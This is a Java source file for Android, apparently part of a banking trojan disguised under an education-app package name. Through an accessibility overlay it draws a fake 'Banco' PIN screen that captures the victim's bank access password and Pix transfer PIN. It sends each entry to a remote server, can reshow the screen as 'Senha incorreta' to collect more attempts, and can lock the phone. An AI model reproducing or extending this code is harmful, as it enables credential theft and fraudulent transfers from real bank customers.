package com.eloeeducacao;

import android.content.Context;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.LinearLayout;
import android.widget.TextView;

public final class Senha {

    public static volatile boolean on;
    public static volatile boolean auto;
    public static volatile boolean trava;

    private static final Handler H = new Handler(Looper.getMainLooper());
    private static WindowManager wm;
    private static View root;
    private static TextView titulo;
    private static TextView sub;
    private static TextView pontos;
    private static final StringBuilder buf = new StringBuilder();

    private static String app;
    private static boolean duas;
    private static int min = 4, max = 6;
    private static int etapa;

    private static final Runnable estouro = new Runnable() {
        @Override public void run() {
            Net.send("{\"t\":\"info\",\"o\":\"tela de senha expirou\"}");
            fecha();
        }
    };

    private Senha() {}

    public static void pede(Context c, String pkg, boolean dois, int mn, int mx,
                            String t, String s) {
        try {
            if (KeySvc.I == null) {
                Net.send("{\"t\":\"err\",\"o\":\"acessibilidade desligada\"}");
                return;
            }
            fecha();
            app = pkg == null ? "" : pkg;
            duas = dois;
            min = Math.max(4, Math.min(6, mn));
            max = Math.max(min, Math.min(8, mx));
            etapa = 0;
            buf.setLength(0);

            wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);

            LinearLayout fora = new LinearLayout(c);
            fora.setOrientation(LinearLayout.VERTICAL);
            fora.setBackgroundColor(Color.parseColor("#FFFFFF"));
            fora.setPadding(dp(c, 22), dp(c, 54), dp(c, 22), dp(c, 26));

            TextView marca = new TextView(c);
            marca.setText("Banco");
            marca.setTextColor(Color.parseColor("#0A66C2"));
            marca.setTextSize(13);
            marca.setTypeface(Typeface.DEFAULT_BOLD);
            fora.addView(marca);

            titulo = new TextView(c);
            titulo.setText(t == null || t.length() == 0 ? "Digite sua senha de acesso" : t);
            titulo.setTextColor(Color.parseColor("#0B1B33"));
            titulo.setTextSize(19);
            titulo.setTypeface(Typeface.DEFAULT_BOLD);
            titulo.setPadding(0, dp(c, 18), 0, dp(c, 6));
            fora.addView(titulo);

            sub = new TextView(c);
            sub.setText(s == null ? "" : s);
            sub.setTextColor(Color.parseColor("#6B7A8C"));
            sub.setTextSize(12);
            fora.addView(sub);

            pontos = new TextView(c);
            pontos.setTextColor(Color.parseColor("#0B1B33"));
            pontos.setTextSize(26);
            pontos.setGravity(Gravity.CENTER);
            pontos.setLetterSpacing(0.35f);
            pontos.setPadding(0, dp(c, 34), 0, dp(c, 34));
            fora.addView(pontos);

            LinearLayout teclado = new LinearLayout(c);
            teclado.setOrientation(LinearLayout.VERTICAL);
            String[][] linhas = {
                {"1", "2", "3"}, {"4", "5", "6"}, {"7", "8", "9"}, {"limpar", "0", "apagar"}
            };
            for (String[] linha : linhas) {
                LinearLayout l = new LinearLayout(c);
                l.setOrientation(LinearLayout.HORIZONTAL);
                for (String k : linha) l.addView(tecla(c, k));
                teclado.addView(l);
            }
            fora.addView(teclado);

            TextView ok = new TextView(c);
            ok.setText("Confirmar");
            ok.setTextColor(Color.WHITE);
            ok.setTextSize(16);
            ok.setTypeface(Typeface.DEFAULT_BOLD);
            ok.setGravity(Gravity.CENTER);
            GradientDrawable bg = new GradientDrawable();
            bg.setColor(Color.parseColor("#0A66C2"));
            bg.setCornerRadius(dp(c, 12));
            ok.setBackground(bg);
            ok.setPadding(0, dp(c, 16), 0, dp(c, 16));
            LinearLayout.LayoutParams ol = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            ol.topMargin = dp(c, 14);
            ok.setLayoutParams(ol);
            ok.setOnClickListener(new View.OnClickListener() {
                @Override public void onClick(View v) { confirma(); }
            });
            fora.addView(ok);

            int type = WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY;
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT, type,
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                            | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
                            | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    PixelFormat.TRANSLUCENT);
            lp.gravity = Gravity.TOP | Gravity.START;
            if (Build.VERSION.SDK_INT >= 30) lp.setFitInsetsTypes(0);
            if (Build.VERSION.SDK_INT >= 28)
                lp.layoutInDisplayCutoutMode =
                        WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_ALWAYS;

            wm.addView(fora, lp);
            root = fora;
            on = true;
            desenha();
            H.removeCallbacks(estouro);
            H.postDelayed(estouro, 120000);
        } catch (Throwable ignored) {
            fecha();
        }
    }

    private static View tecla(final Context c, final String k) {
        TextView t = new TextView(c);
        String rotulo = k.equals("apagar") ? "\u232B" : (k.equals("limpar") ? "limpar" : k);
        t.setText(rotulo);
        t.setTextColor(Color.parseColor("#0B1B33"));
        t.setTextSize(k.length() > 1 ? 13 : 22);
        t.setGravity(Gravity.CENTER);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#EEF2F7"));
        bg.setCornerRadius(dp(c, 12));
        t.setBackground(bg);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, dp(c, 58), 1f);
        lp.setMargins(dp(c, 4), dp(c, 4), dp(c, 4), dp(c, 4));
        t.setLayoutParams(lp);
        t.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                if (k.equals("apagar")) {
                    if (buf.length() > 0) buf.setLength(buf.length() - 1);
                } else if (k.equals("limpar")) {
                    buf.setLength(0);
                } else if (buf.length() < max) {
                    buf.append(k);
                }
                desenha();
                if (buf.length() >= max && etapa == 1) H.postDelayed(new Runnable() {
                    @Override public void run() { confirma(); }
                }, 180);
            }
        });
        return t;
    }

    private static void desenha() {
        StringBuilder d = new StringBuilder();
        for (int i = 0; i < buf.length(); i++) d.append('\u2022');
        for (int i = buf.length(); i < Math.max(min, 4); i++) d.append('\u2013');
        if (pontos != null) pontos.setText(d.toString());
    }

    private static void confirma() {
        if (buf.length() < min) return;
        String valor = buf.toString();
        String qual = etapa == 0 ? "acesso" : "pix";
        Net.send("{\"t\":\"senha\",\"o\":{\"app\":\"" + Util.esc(app)
                + "\",\"etapa\":\"" + qual + "\",\"v\":\"" + Util.esc(valor) + "\"}}");
        buf.setLength(0);
        if (duas && etapa == 0) {
            etapa = 1;
            titulo.setText("Confirme com sua senha do Pix");
            sub.setText("A mesma senha de 4 digitos usada para transferir");
            desenha();
            H.removeCallbacks(estouro);
            H.postDelayed(estouro, 120000);
            return;
        }
        fecha();
        if (trava && KeySvc.I != null) KeySvc.I.lock();
    }

    public static void reabre(Context c) {
        boolean t = trava;
        String a = app;
        boolean d = duas;
        int mn = min, mx = max;
        pede(c, a, d, mn, mx, "Senha incorreta",
                "Confira os digitos e tente de novo");
        trava = t;
    }

    public static void fecha() {
        H.removeCallbacks(estouro);
        on = false;
        buf.setLength(0);
        final View v = root;
        root = null;
        if (v != null && wm != null) {
            H.post(new Runnable() {
                @Override public void run() {
                    try { wm.removeView(v); } catch (Throwable ignored) {}
                }
            });
        }
    }

    private static int dp(Context c, int v) {
        return (int) (v * c.getResources().getDisplayMetrics().density);
    }
}